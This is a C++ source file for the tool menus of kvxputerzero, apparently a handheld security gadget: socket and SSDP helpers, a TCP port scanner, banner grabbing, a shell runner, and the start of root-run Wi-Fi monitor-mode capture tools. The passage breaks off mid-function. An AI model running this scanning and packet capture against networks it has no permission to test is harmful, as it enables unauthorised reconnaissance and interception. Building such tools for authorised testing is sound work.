// Tool screens for kvxputerzero: channel tool menus, Discovery tools, and every ToolId run screen.
//
// Navigation model
// ----------------
// Tools are addressed by (ToolId, tool_param). tool_param encodes a tiny "stage[:arg]" state so
// a single ToolId can show a menu, a prompt, and a run screen one after another. Sub-steps are
// opened through nav(), which calls vm.open_tool(...) and, when we are already on
// AppPage::ToolRun, bounces through AppPage::ToolPrompt so the ScreenManager sees a page change
// and rebuilds the screen. The ScreenManager must therefore build BOTH AppPage::ToolRun and
// AppPage::ToolPrompt via make_tool_run_screen(), AppPage::ToolMenu via make_channel_tool_menu()
// and AppPage::Discovery via make_discovery_screen().
//
// ToolId::None is used for small generic helpers: "info:<text>" (one-line result list),
// "ethlink", "gpsfolder" and "filter" (legacy discovery filter prompt).
//
// All blocking work runs in RunScreen workers (cancel = Esc). Platform helpers report errors as
// strings, so nothing here hangs on desktop builds that lack BlueZ, nmcli, ALSA, etc.

#include "i18n.h"
#include "tool_screens.h"
#include "hw_profile.h"

#include "cap_networks.h"
#include "redteam_install.h"

#include "favorites_actions.h"
#include "launch_catalog.h"
#include "cap_screens.h"
#include "gps_screens.h"
#include "pcconnect_screens.h"
#include "uhf_screens.h"
#include "discovery_map_layers.h"
#include "map_screen.h"
#include "network_library.h"
#include "audio.h"
#include "ble_scan.h"
#include "dns_query.h"
#include "fs_root.h"
#include "gps_fix.h"
#include "http_get.h"
#include "i2c_scan.h"
#include "ir_lib.h"
#include "ir_lirc.h"
#include "ldap_read.h"
#include "net_info.h"
#include "recon_scan.h"
#include "csv_sheet_screen.h"
#include "doc_screen.h"
#include "dtmf_dialer_screen.h"
#include "file_text_screen.h"
#include "sam_screen.h"
#include "info_screen.h"
#include "net_analyzer_screen.h"
#include "menu_icons.h"
#include "theme.h"
#include "ui_const.h"
#include "options_list_screen.h"
#include "prompt_screen.h"
#include "result_list_screen.h"
#include "device_classify.h"
#include "kvxgotchi_screen.h"
#include "run_screen.h"
#include "wardrive_screen.h"
#include "shell_util.h"
#include "sip_options.h"
#include "tagtinker_lib.h"
#include "tcp_probe.h"
#include "cvelib.h"
#include "cvss_calc_screen.h"
#include "oui_lib.h"
#include "elements.h"
#include "elements_table_screen.h"
#include "tvbgone_lib.h"
#include "uart_session.h"
#include "user_paths.h"
#include "file_share_screen.h"
#include "file_share_server.h"
#include "roku_screen.h"
#include "hid_remote_screen.h"
#include "mass_storage_screen.h"
#include "floppy.h"
#include "mass_storage.h"
#include "jam_detect_screen.h"
#include "radio_screen.h"
#include "world_radio_screen.h"
#include "world_radio_session.h"
#include "usb_probe.h"
#include "wifi_analyzer_screen.h"
#include "elevate.h"
#include "sandbox.h"
#include "wifi_monitor.h"
#include "wifi_scan.h"

#include <arpa/inet.h>
#include <csignal>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <poll.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>

#include <algorithm>
#include <atomic>
#include <cctype>
#include <cerrno>
#include <chrono>
#include <cmath>
#include <cstdarg>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <functional>
#include <initializer_list>
#include <map>
#include <optional>
#include <memory>
#include <mutex>
#include <set>
#include <sstream>
#include <string>
#include <thread>
#include <utility>
#include <vector>

namespace app {
namespace {

namespace fs = std::filesystem;
using model::ToolId;
using screen::MenuEntry;
using VM = viewmodel::BaseViewModel;
using Screen = std::unique_ptr<screen::KvxScreen>;
using Cancel = std::atomic<bool>;
using Log = std::function<void(const std::string&)>;
using Status = std::function<void(const std::string&)>;
using Worker = screen::RunScreen::WorkerFn;

// ---------------------------------------------------------------------------------------------
// Small string / file helpers
// ---------------------------------------------------------------------------------------------

std::string trim(const std::string& s) {
    size_t b = 0;
    size_t e = s.size();
    while (b < e && std::isspace(static_cast<unsigned char>(s[b]))) ++b;
    while (e > b && std::isspace(static_cast<unsigned char>(s[e - 1]))) --e;
    return s.substr(b, e - b);
}

std::string lower(std::string s) {
    for (auto& c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    return s;
}

bool contains_ci(const std::string& hay, const std::string& needle) {
    if (needle.empty()) return true;
    return lower(hay).find(lower(needle)) != std::string::npos;
}

std::vector<std::string> split_lines(const std::string& text) {
    std::vector<std::string> out;
    std::istringstream iss(text);
    std::string line;
    while (std::getline(iss, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();
        out.push_back(line);
    }
    return out;
}

std::vector<std::string> split_ws(const std::string& text) {
    std::vector<std::string> out;
    std::istringstream iss(text);
    std::string tok;
    while (iss >> tok) out.push_back(tok);
    return out;
}

std::string printable(const std::string& in) {
    std::string out;
    out.reserve(in.size());
    for (unsigned char c : in) out.push_back((c >= 32 && c < 127) ? static_cast<char>(c) : (c == '\t' ? ' ' : '.'));
    return out;
}

std::string shorten(const std::string& s, size_t n) {
    if (i18n::clip(s, n).size() == s.size()) return s;
    return i18n::clip(s, n > 1 ? n - 1 : n) + "~";
}

std::string read_text_file(const std::string& path) {
    std::ifstream in(path, std::ios::binary);
    if (!in) return {};
    std::ostringstream ss;
    ss << in.rdbuf();
    return ss.str();
}

bool write_text_file(const std::string& path, const std::string& text) {
    std::ofstream out(path, std::ios::binary | std::ios::trunc);
    if (!out) return false;
    out << text;
    return static_cast<bool>(out);
}

std::string read_config_value(const char* name, const std::string& def) {
    const std::string v = trim(read_text_file(tools::config_file(name)));
    return v.empty() ? def : v;
}

std::string home_dir() {
    if (const char* h = std::getenv("HOME")) {
        if (*h) return h;
    }
    return tools::config_dir();
}

std::string ensure_subdir(const std::string& name) {
    // User-facing generated files (captures, mic recordings, scripts, media, loot,
    // dead-drop, pcconnect) live under ~/kvxputer/<name>, not the hidden config dir.
    return tools::data_dir(name.c_str());
}

std::string shell_quote(const std::string& s) {
    std::string out = "'";
    for (char c : s) {
        if (c == '\'') out += "'\\''";
        else out.push_back(c);
    }
    out.push_back('\'');
    return out;
}

bool valid_host(const std::string& h) {
    if (h.empty() || h.size() > 253) return false;
    for (unsigned char c : h) {
        if (!(std::isalnum(c) || c == '.' || c == '-' || c == '_' || c == ':')) return false;
    }
    return true;
}

bool parse_port(const std::string& s, uint16_t& out) {
    const std::string t = trim(s);
    if (t.empty() || t.size() > 5) return false;
    for (unsigned char c : t) {
        if (!std::isdigit(c)) return false;
    }
    const long v = std::strtol(t.c_str(), nullptr, 10);
    if (v < 1 || v > 65535) return false;
    out = static_cast<uint16_t>(v);
    return true;
}

// "host", "host:port" or "host port".
bool split_host_port(const std::string& in, std::string& host, uint16_t& port, uint16_t def_port) {
    const std::string t = trim(in);
    if (t.empty()) return false;
    port = def_port;
    const auto toks = split_ws(t);
    if (toks.size() >= 2) {
        host = toks[0];
        if (!parse_port(toks[1], port)) return false;
        return valid_host(host);
    }
    const auto colon = t.rfind(':');
    if (colon != std::string::npos && t.find(':') == colon) {
        host = t.substr(0, colon);
        if (!parse_port(t.substr(colon + 1), port)) return false;
    } else {
        host = t;
    }
    return valid_host(host);
}

// The platform helpers take a plain bool* cancel flag; std::atomic<bool> is a single byte on
// every target we build for, so the worker's cancel atomic can be handed over directly.
static_assert(sizeof(std::atomic<bool>) == sizeof(bool), "atomic<bool> must be bool-sized");
bool* cancel_ptr(Cancel& c) {
    return reinterpret_cast<bool*>(&c);
}

bool sleep_cancel(Cancel& cancel, int ms) {
    int left = ms;
    while (left > 0 && !cancel) {
        const int step = std::min(left, 50);
        std::this_thread::sleep_for(std::chrono::milliseconds(step));
        left -= step;
    }
    return !cancel;
}

void log_lines(const Log& log, const std::string& text) {
    for (const auto& l : split_lines(text)) {
        if (!l.empty()) log(l);
    }
}

std::string timestamp_name() {
    const std::time_t t = std::time(nullptr);
    std::tm tmv{};
    localtime_r(&t, &tmv);
    char buf[32];
    std::strftime(buf, sizeof(buf), "%Y%m%d-%H%M%S", &tmv);
    return buf;
}

// ---------------------------------------------------------------------------------------------
// tool_param "stage[:arg]" + navigation
// ---------------------------------------------------------------------------------------------

struct Stage {
    std::string name;
    std::string arg;
};

Stage parse_stage(const std::string& p) {
    const auto c = p.find(':');
    if (c == std::string::npos) return {p, {}};
    return {p.substr(0, c), p.substr(c + 1)};
}

void nav(VM& vm, ToolId id, const std::string& stage, const std::string& arg = {}) {
    const auto prev = vm.current_page();
    std::string param = stage;
    if (!arg.empty()) param += ":" + arg;
    vm.open_tool(id, param);
    // Same-page navigation is ignored by the ScreenManager, so alternate between two pages.
    if (prev == model::AppPage::ToolRun) vm.show_page(model::AppPage::ToolPrompt);
}

void nav_info(VM& vm, const std::string& text) {
    nav(vm, ToolId::None, "info", text);
}

// ---------------------------------------------------------------------------------------------
// Screen builders
// ---------------------------------------------------------------------------------------------

Screen make_options(VM& vm, AssetManager& assets, const std::string& title, std::vector<MenuEntry> entries) {
    if (entries.empty()) entries.push_back({tr("(empty)"), [&vm]() { vm.go_back(); }});
    return std::make_unique<screen::OptionsListScreen>(vm, assets, title, std::move(entries));
}

// Tools that transmit, poison or reveal secrets start their worker as soon as the screen
// shows. The sudo prompt used to be the only pause; a root session skips it, so ask first.
// Reopens the tool with stage "go" (kept through the password prompt).
Screen confirm_start(VM& vm, ToolId id, AssetManager& assets, const std::string& title, const Stage& st,
                     const char* start_label = nullptr) {
    if (st.name == "go" || st.name == "resume") return {};
    return make_options(vm, assets, title,
                        {{start_label ? start_label : tr("Start"), [&vm, id]() { vm.open_tool(id, "go"); }},
                         {tr("Back"), [&vm]() { vm.go_back(); }}});
}

Screen make_results(VM& vm, AssetManager& assets, const std::string& title, std::vector<std::string> lines,
                    std::function<void()> on_save = nullptr) {
    return std::make_unique<screen::ResultListScreen>(vm, assets, title, std::move(lines), std::move(on_save));
}

Screen make_prompt(VM& vm, AssetManager& assets, const std::string& title, const std::string& hint,
                   const std::string& initial, screen::PromptScreen::ConfirmFn fn, bool secret = false) {
    return std::make_unique<screen::PromptScreen>(vm, assets, title, hint, initial, std::move(fn), secret);
}

bool monitor_adapter_selected() {
    std::string err;
    const std::string saved = platform::load_monitor_iface();
    return !platform::monitor_iface_is_onboard(saved) && platform::monitor_iface_valid(saved, err);
}

Screen make_run(VM& vm, AssetManager& assets, const std::string& title, Worker worker,
                std::string help = "") {
    return std::make_unique<screen::RunScreen>(vm, assets, title, std::move(worker),
                                               screen::RunScreen::DoneFn{}, std::move(help));
}

// Variant with a completion callback (fires on the UI thread after the worker
// joins — natural finish or Esc). Used to auto-advance multi-step flows.
Screen make_run(VM& vm, AssetManager& assets, const std::string& title, Worker worker,
                screen::RunScreen::DoneFn on_done) {
    return std::make_unique<screen::RunScreen>(vm, assets, title, std::move(worker), std::move(on_done));
}

Screen make_info(VM& vm, AssetManager& assets, const std::string& title, const std::string& text) {
    // Documents / help / confirmations — never menu rows.
    return std::make_unique<screen::DocScreen>(vm, assets, title, text);
}

// Password prompt before a raw socket helper. After a successful grant, reopen the same tool.
Screen ask_net_caps(VM& vm, AssetManager& assets, ToolId id, const std::string& param) {
    if (const std::string msg = platform::sandbox_root_block_message(); !msg.empty()) {
        return std::make_unique<screen::DocScreen>(vm, assets, "Administrator", msg,
                                                   platform::sandbox_root_copy_text());
    }
    if (!platform::sudo_available()) {
        return make_info(vm, assets, tr("Administrator"),
                         "This tool needs raw network access. sudo is not installed, so the password prompt cannot run.");
    }
    return make_prompt(
        vm, assets, tr("Enter password"),
        tr("Type your device administrator password, then press Enter. It is not saved."), "",
        [&vm, id, param](const std::string& pw) {
            std::string err;
            if (!platform::grant_net_helpers(pw, err)) {
                nav_info(vm, err.empty() ? "sudo failed" : err);
                return;
            }
            vm.open_tool(id, param);
        },
        true);
}

// Root password / net-cap grant, or sandbox warning when elevation cannot work.
Screen require_root_session(VM& vm, AssetManager& assets, ToolId id, const std::string& param) {
    if (platform::root_session_ready()) return {};
    if (const std::string msg = platform::sandbox_root_block_message(); !msg.empty()) {
        return std::make_unique<screen::DocScreen>(vm, assets, "Administrator", msg,
                                                   platform::sandbox_root_copy_text());
    }
    return ask_net_caps(vm, assets, id, param);
}

// BLE tools need the adapter powered. Offer a one-tap enable, then reopen the tool.
Screen require_ble_radio(VM& vm, AssetManager& assets, ToolId id, const std::string& param) {
    if (platform::ble_power_is_on()) return {};
    return make_options(vm, assets, tr("Bluetooth is off"),
                        {{tr("This tool needs Bluetooth enabled."), {}},
                         {tr("Turn Bluetooth on"), [&vm, id, param]() {
                              std::string err;
                              if (!platform::ble_power_on(err) || !platform::ble_power_is_on()) {
                                  nav_info(vm, err.empty() ? "Could not enable Bluetooth" : err);
                                  return;
                              }
                              vm.open_tool(id, param);
                          }}});
}

Screen make_info_card(VM& vm, AssetManager& assets, const std::string& title,
                      screen::InfoScreen::Fields fields, const std::string& status = "OK",
                      view::StatusPillKind kind = view::StatusPillKind::Ok) {
    return std::make_unique<screen::InfoScreen>(vm, assets, title, std::move(fields), status, kind);
}

Screen make_info_card(VM& vm, AssetManager& assets, const std::string& title,
                      screen::InfoScreen::WorkerFn worker) {
    return std::make_unique<screen::InfoScreen>(vm, assets, title, std::move(worker));
}

Screen make_info_card(VM& vm, AssetManager& assets, const std::string& title,
                      screen::InfoScreen::LiveWorkerFn live_worker) {
    return std::make_unique<screen::InfoScreen>(vm, assets, title, std::move(live_worker));
}

// Prompt then continue to `next_stage` with the typed value as arg.
Screen ask_then(VM& vm, AssetManager& assets, ToolId id, const std::string& title, const std::string& hint,
                const std::string& initial, const std::string& next_stage) {
    return make_prompt(vm, assets, title, hint, initial,
                       [&vm, id, next_stage](const std::string& v) { nav(vm, id, next_stage, trim(v)); });
}

MenuEntry stage_entry(VM& vm, ToolId id, const std::string& label, const std::string& stage,
                      const std::string& arg = {}) {
    return {label, [&vm, id, stage, arg]() { nav(vm, id, stage, arg); }};
}

// ---------------------------------------------------------------------------------------------
// Socket helpers (POSIX)
// ---------------------------------------------------------------------------------------------

void close_fd(int& fd) {
    if (fd >= 0) {
        ::close(fd);
        fd = -1;
    }
}

void set_nonblock(int fd, bool on) {
    const int fl = fcntl(fd, F_GETFL, 0);
    if (fl < 0) return;
    fcntl(fd, F_SETFL, on ? (fl | O_NONBLOCK) : (fl & ~O_NONBLOCK));
}

int listen_on(const std::string& addr, uint16_t port, std::string& err) {
    const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        err = std::strerror(errno);
        return -1;
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    sockaddr_in sa{};
    sa.sin_family = AF_INET;
    sa.sin_port = htons(port);
    if (inet_pton(AF_INET, addr.c_str(), &sa.sin_addr) != 1) {
        err = "bad address";
        ::close(fd);
        return -1;
    }
    if (::bind(fd, reinterpret_cast<sockaddr*>(&sa), sizeof(sa)) != 0 || ::listen(fd, 16) != 0) {
        err = std::strerror(errno);
        ::close(fd);
        return -1;
    }
    set_nonblock(fd, true);
    return fd;
}

std::string peer_string(const sockaddr_in& sa) {
    char ip[INET_ADDRSTRLEN] = {0};
    inet_ntop(AF_INET, &sa.sin_addr, ip, sizeof(ip));
    return sfmt("%s:%u", ip, static_cast<unsigned>(ntohs(sa.sin_port)));
}

// Returns an accepted (blocking) fd or -1 on timeout/cancel.
int accept_poll(int lfd, Cancel& cancel, int timeout_ms, std::string* peer = nullptr) {
    if (cancel) return -1;
    pollfd p{lfd, POLLIN, 0};
    const int r = ::poll(&p, 1, timeout_ms);
    if (r <= 0) return -1;
    sockaddr_in sa{};
    socklen_t len = sizeof(sa);
    const int fd = ::accept(lfd, reinterpret_cast<sockaddr*>(&sa), &len);
    if (fd < 0) return -1;
    set_nonblock(fd, false);
    if (peer) *peer = peer_string(sa);
    return fd;
}

int connect_tcp(const std::string& host, uint16_t port, int timeout_ms, Cancel& cancel, std::string& err) {
    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    const std::string port_s = std::to_string(port);
    const int gai = getaddrinfo(host.c_str(), port_s.c_str(), &hints, &res);
    if (gai != 0 || !res) {
        err = std::string("resolve failed: ") + gai_strerror(gai);
        return -1;
    }
    int result = -1;
    for (addrinfo* ai = res; ai && result < 0; ai = ai->ai_next) {
        const int fd = ::socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (fd < 0) continue;
        set_nonblock(fd, true);
        int rc = ::connect(fd, ai->ai_addr, ai->ai_addrlen);
        if (rc != 0 && errno == EINPROGRESS) {
            int waited = 0;
            while (waited < timeout_ms && !cancel) {
                pollfd p{fd, POLLOUT, 0};
                const int pr = ::poll(&p, 1, 100);
                if (pr > 0) {
                    int soerr = 0;
                    socklen_t sl = sizeof(soerr);
                    getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &sl);
                    rc = soerr == 0 ? 0 : -1;
                    if (soerr != 0) errno = soerr;
                    break;
                }
                waited += 100;
            }
            if (rc != 0 && (waited >= timeout_ms || cancel)) errno = cancel ? ECANCELED : ETIMEDOUT;
        }
        if (rc == 0) {
            set_nonblock(fd, false);
            result = fd;
        } else {
            err = std::strerror(errno);
            ::close(fd);
        }
    }
    freeaddrinfo(res);
    return result;
}

bool send_all(int fd, const void* data, size_t len) {
    const auto* p = static_cast<const uint8_t*>(data);
    while (len > 0) {
        const ssize_t n = ::send(fd, p, len, MSG_NOSIGNAL);
        if (n < 0) {
            if (errno == EINTR) continue;
            return false;
        }
        p += n;
        len -= static_cast<size_t>(n);
    }
    return true;
}

bool send_all(int fd, const std::string& s) {
    return send_all(fd, s.data(), s.size());
}

// 1 = got n bytes, 0 = timeout/cancel, -1 = closed/error.
int read_exact(int fd, uint8_t* buf, size_t n, Cancel& cancel, int total_ms) {
    size_t got = 0;
    int waited = 0;
    while (got < n) {
        if (cancel || waited >= total_ms) return 0;
        pollfd p{fd, POLLIN, 0};
        const int r = ::poll(&p, 1, 100);
        if (r < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (r == 0) {
            waited += 100;
            continue;
        }
        const ssize_t k = ::recv(fd, buf + got, n - got, 0);
        if (k <= 0) return -1;
        got += static_cast<size_t>(k);
    }
    return 1;
}

// Splits a byte stream into log lines.
struct LineSplitter {
    std::string buf;
    void feed(const std::string& data, const Log& log) {
        for (char c : data) {
            if (c == '\n') {
                emit(log);
            } else if (c != '\r') {
                buf.push_back(c);
                if (buf.size() >= 72) emit(log);
            }
        }
    }
    void emit(const Log& log) {
        if (!buf.empty()) log(printable(buf));
        buf.clear();
    }
};

struct TelnetFilter {
    int state = 0; // 0 data, 1 IAC, 2 option byte follows, 3 subneg, 4 subneg IAC
    uint8_t cmd = 0;
    std::string process(int fd, const uint8_t* in, size_t n) {
        std::string out;
        for (size_t i = 0; i < n; ++i) {
            const uint8_t b = in[i];
            switch (state) {
            case 0:
                if (b == 255) state = 1;
                else out.push_back(static_cast<char>(b));
                break;
            case 1:
                if (b == 255) {
                    out.push_back(static_cast<char>(255));
                    state = 0;
                } else if (b >= 251 && b <= 254) {
                    cmd = b;
                    state = 2;
                } else if (b == 250) {
                    state = 3;
                } else {
                    state = 0;
                }
                break;
            case 2: {
                uint8_t reply[3] = {255, 0, b};
                if (cmd == 253) reply[1] = 252; // DO -> WONT
                else if (cmd == 251) reply[1] = 254; // WILL -> DONT
                if (reply[1] != 0) send_all(fd, reply, 3);
                state = 0;
                break;
            }
            case 3:
                if (b == 255) state = 4;
                break;
            case 4:
                state = (b == 240) ? 0 : 3;
                break;
            }
        }
        return out;
    }
};

// Reads until the peer closes or cancel. Echoes received text to the log.
void session_loop(int fd, Cancel& cancel, const Log& log, bool telnet) {
    LineSplitter ls;
    TelnetFilter tf;
    uint8_t buf[1024];
    while (!cancel) {
        pollfd p{fd, POLLIN, 0};
        const int r = ::poll(&p, 1, 200);
        if (r < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (r == 0) continue;
        const ssize_t n = ::recv(fd, buf, sizeof(buf), 0);
        if (n <= 0) break;
        if (telnet) ls.feed(tf.process(fd, buf, static_cast<size_t>(n)), log);
        else ls.feed(std::string(reinterpret_cast<char*>(buf), static_cast<size_t>(n)), log);
    }
    ls.emit(log);
}

// ---------------------------------------------------------------------------------------------
// SSDP (UDP multicast) helper
// ---------------------------------------------------------------------------------------------

struct SsdpHit {
    std::string from;
    std::string location;
    std::string server;
    std::string st;
};

std::string header_value(const std::string& text, const std::string& name) {
    for (const auto& line : split_lines(text)) {
        const auto colon = line.find(':');
        if (colon == std::string::npos) continue;
        if (lower(trim(line.substr(0, colon))) == lower(name)) return trim(line.substr(colon + 1));
    }
    return {};
}

std::vector<SsdpHit> ssdp_search(const std::string& st, int wait_ms, Cancel& cancel, std::string& err) {
    std::vector<SsdpHit> hits;
    const int fd = ::socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) {
        err = std::strerror(errno);
        return hits;
    }
    int ttl = 2;
    setsockopt(fd, IPPROTO_IP, IP_MULTICAST_TTL, &ttl, sizeof(ttl));
    sockaddr_in dst{};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(1900);
    inet_pton(AF_INET, "239.255.255.250", &dst.sin_addr);
    const std::string msg = "M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 2\r\nST: " +
                            st + "\r\n\r\n";
    if (::sendto(fd, msg.data(), msg.size(), 0, reinterpret_cast<sockaddr*>(&dst), sizeof(dst)) < 0) {
        err = std::strerror(errno);
        ::close(fd);
        return hits;
    }
    const auto deadline = std::chrono::steady_clock::now() + std::chrono::milliseconds(wait_ms);
    std::set<std::string> seen;
    while (!cancel && std::chrono::steady_clock::now() < deadline) {
        pollfd p{fd, POLLIN, 0};
        if (::poll(&p, 1, 200) <= 0) continue;
        char buf[2048];
        sockaddr_in from{};
        socklen_t fl = sizeof(from);
        const ssize_t n = ::recvfrom(fd, buf, sizeof(buf) - 1, 0, reinterpret_cast<sockaddr*>(&from), &fl);
        if (n <= 0) continue;
        buf[n] = '\0';
        SsdpHit h;
        char ip[INET_ADDRSTRLEN] = {0};
        inet_ntop(AF_INET, &from.sin_addr, ip, sizeof(ip));
        h.from = ip;
        const std::string text(buf, static_cast<size_t>(n));
        h.location = header_value(text, "LOCATION");
        h.server = header_value(text, "SERVER");
        h.st = header_value(text, "ST");
        const std::string key = h.from + "|" + h.location + "|" + h.st;
        if (seen.insert(key).second) hits.push_back(std::move(h));
    }
    ::close(fd);
    return hits;
}

// ---------------------------------------------------------------------------------------------
// Goertzel (DTMF / spectrum / morse)
// ---------------------------------------------------------------------------------------------

double goertzel_power(const int16_t* x, size_t n, double freq, double rate) {
    const double w = 2.0 * M_PI * freq / rate;
    const double coeff = 2.0 * std::cos(w);
    double s1 = 0;
    double s2 = 0;
    for (size_t i = 0; i < n; ++i) {
        const double s = x[i] + coeff * s1 - s2;
        s2 = s1;
        s1 = s;
    }
    return s1 * s1 + s2 * s2 - coeff * s1 * s2;
}

double energy_of(const std::vector<int16_t>& x) {
    double e = 0;
    for (int16_t v : x) e += static_cast<double>(v) * v;
    return e;
}

// ---------------------------------------------------------------------------------------------
// Channel menu helpers
// ---------------------------------------------------------------------------------------------

std::string captures_dir() {
    const std::string saved = trim(read_text_file(tools::config_file("captures_path.txt")));
    if (!saved.empty()) return saved;
    return ensure_subdir("captures");
}

std::vector<std::string> ethernet_link_lines() {
    std::string err;
    const auto ifaces = platform::list_net_ifaces(err);
    std::vector<std::string> lines;
    for (const auto& i : ifaces) {
        if (i.kind != "ethernet") continue;
        lines.push_back(sfmt("%s  %s%s", i.name.c_str(), i.up ? "UP" : "DOWN",
                             i.state.empty() ? "" : (" (" + i.state + ")").c_str()));
        if (!i.hw_address.empty()) lines.push_back("MAC " + i.hw_address);
        if (!i.ipv4.empty()) {
            lines.push_back(i.prefix >= 0 ? sfmt("IPv4 %s/%d", i.ipv4.c_str(), i.prefix) : "IPv4 " + i.ipv4);
        }
        if (!i.gateway.empty()) lines.push_back("GW " + i.gateway);
        if (!i.dns.empty()) lines.push_back("DNS " + i.dns);
    }
    if (lines.empty()) lines.push_back("No ethernet interface found");
    if (!err.empty()) lines.push_back("note: " + err);
    return lines;
}

// ---------------------------------------------------------------------------------------------
// Net tools: NetToolkit
// ---------------------------------------------------------------------------------------------

std::vector<uint16_t> parse_port_list(const std::string& spec) {
    std::vector<uint16_t> out;
    if (spec.empty()) {
        static const uint16_t kCommon[] = {21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 995, 1883, 3306, 3389, 5900, 8080, 8443};
        out.assign(std::begin(kCommon), std::end(kCommon));
        return out;
    }
    std::stringstream ss(spec);
    std::string part;
    while (std::getline(ss, part, ',')) {
        part = trim(part);
        const auto dash = part.find('-');
        if (dash != std::string::npos) {
            uint16_t a = 0;
            uint16_t b = 0;
            if (parse_port(part.substr(0, dash), a) && parse_port(part.substr(dash + 1), b) && a <= b) {
                for (uint32_t p = a; p <= b && out.size() < 1024; ++p) out.push_back(static_cast<uint16_t>(p));
            }
        } else {
            uint16_t p = 0;
            if (parse_port(part, p) && out.size() < 1024) out.push_back(p);
        }
    }
    return out;
}

Screen make_port_scan(VM& vm, AssetManager& assets, const std::string& arg) {
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("Port Scan"), N_("Port"),
        [arg](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
              const screen::WardriveScreen::StatusFn& status) {
            const auto toks = split_ws(arg);
            if (toks.empty() || !valid_host(toks[0])) {
                status("usage: host [ports e.g. 22,80,443 or 1-1024]");
                return;
            }
            const auto ports = parse_port_list(toks.size() > 1 ? toks[1] : "");
            if (ports.empty()) {
                status("no valid ports");
                return;
            }
            status(sfmt(tr("scanning %s (%zu ports)"), toks[0].c_str(), ports.size()));
            std::vector<screen::WardriveRow> rows;
            int open = 0;
            for (size_t i = 0; i < ports.size() && !cancel; ++i) {
                status(sfmt(tr("port %u  (%zu/%zu)"), ports[i], i + 1, ports.size()));
                const auto r = platform::tcp_probe(toks[0], ports[i], 400, false);
                if (r.open) {
                    ++open;
                    screen::WardriveRow row;
                    row.key = std::to_string(ports[i]);
                    row.name = std::to_string(ports[i]);
                    row.channel = std::to_string(ports[i]);
                    row.mark = "OPEN";
                    row.details = {{N_("Port"), std::to_string(ports[i])}, {N_("Host"), toks[0]}};
                    rows.push_back(std::move(row));
                    set_rows(rows);
                } else if (i == 0 && !r.error.empty() && r.error.find("resolve") != std::string::npos) {
                    status("error: " + r.error);
                    return;
                }
            }
            status(sfmt(tr("done: %d open"), open));
        });
    scr->set_show_rssi(false);
    scr->set_column_headers(N_("Port"), "", N_("State"));
    return scr;
}

Worker banner_worker(std::string arg) {
    return [arg](Cancel&, const Log& log, const Status& status) {
        std::string host;
        uint16_t port = 0;
        if (!split_host_port(arg, host, port, 80)) {
            log("usage: host port");
            return;
        }
        status("connecting...");
        const auto r = platform::tcp_probe(host, port, 3000, true, 512);
        if (!r.open) {
            log("closed/unreachable" + (r.error.empty() ? std::string() : ": " + r.error));
            return;
        }
        log(sfmt("%s:%u open", host.c_str(), port));
        if (r.banner.empty()) log("(no banner)");
        else {
            for (const auto& l : split_lines(r.banner)) {
                if (!l.empty()) log(printable(l));
            }
        }
    };
}

Worker shell_worker(std::string title_cmd_desc, std::string cmd) {
    return [title_cmd_desc, cmd](Cancel& cancel, const Log& log, const Status& status) {
        status(title_cmd_desc);
        std::string out;
        const int rc = platform::run_shell(cmd + " 2>&1", out);
        if (cancel) return;
        if (out.empty()) log("(no output)");
        for (const auto& l : split_lines(out)) log(printable(l));
        status(rc == 0 ? "done" : sfmt("exit %d", rc));
    };
}

// --- ported attack/capture tools (Phase 1): shared helpers -----------------------------------
// Full path of an executable on PATH, or "" when it is not installed.
std::string which_bin(const std::string& name) {
    std::string out;
    if (platform::run_shell("command -v " + name + " 2>/dev/null", out) != 0) return "";
    out = trim(out);
    const auto nl = out.find('\n');
    if (nl != std::string::npos) out = out.substr(0, nl);
    return out;
}

// Worker that streams a long-running root command into the RunScreen log. Esc
// cancels; run_root_stream signals the child's whole process group.
Worker root_stream_worker(std::string status_text, std::vector<std::string> argv) {
    return [status_text, argv](Cancel& cancel, const Log& log, const Status& status) {
        status(status_text);
        std::string err;
        const bool ok = platform::run_root_stream(
            argv, [&cancel]() { return cancel.load(); },
            [&log](const std::string& line) { log(printable(line)); }, err);
        if (!ok) {
            log(err.empty() ? "could not start" : err);
            status("error");
            return;
        }
        status(cancel ? "stopped" : "finished");
    };
}

// Hold the USB stick in monitor mode via kvxputerzero-wifimon --hold, then run
// tcpdump on the capture iface the helper reports (may be kvxmon).
Worker monitor_tcpdump_worker(std::string status_text, std::string mon_iface,
                              std::vector<std::string> tcpdump_argv) {
    return [status_text, mon_iface, tcpdump_argv](Cancel& cancel, const Log& log, const Status& status) {
        platform::WifiMonitorSession hold;
        std::string err;
        if (!hold.start(mon_iface, err, platform::WifiMonitorSession::Mode::Hold)) {
            log(err.empty() ? "monitor helper failed" : err);
            status("error");
            return;
        }
        const std::string cap = hold.capture_ifname().empty() ? mon_iface : hold.capture_ifname();
        status(status_text + "  (" + cap + ")");
        log("monitor on " + cap);

        // Insert/replace -i <iface> so tcpdump hits the held capture iface.
        std::vector<std::string> argv = tcpdump_argv;
        bool have_i = false;
        for (size_t i = 0; i + 1 < argv.size(); ++i) {
            if (argv[i] == "-i") {
                argv[i + 1] = cap;
                have_i = true;
                break;
            }
        }
        if (!have_i) {
            argv.insert(argv.begin() + 1, "-i");
            argv.insert(argv.begin() + 2, cap);
        }

        const bool ok = platform::run_root_stream(
            argv, [&cancel]() { return cancel.load(); },
            [&log](const std::string& line) { log(printable(line)); }, err);
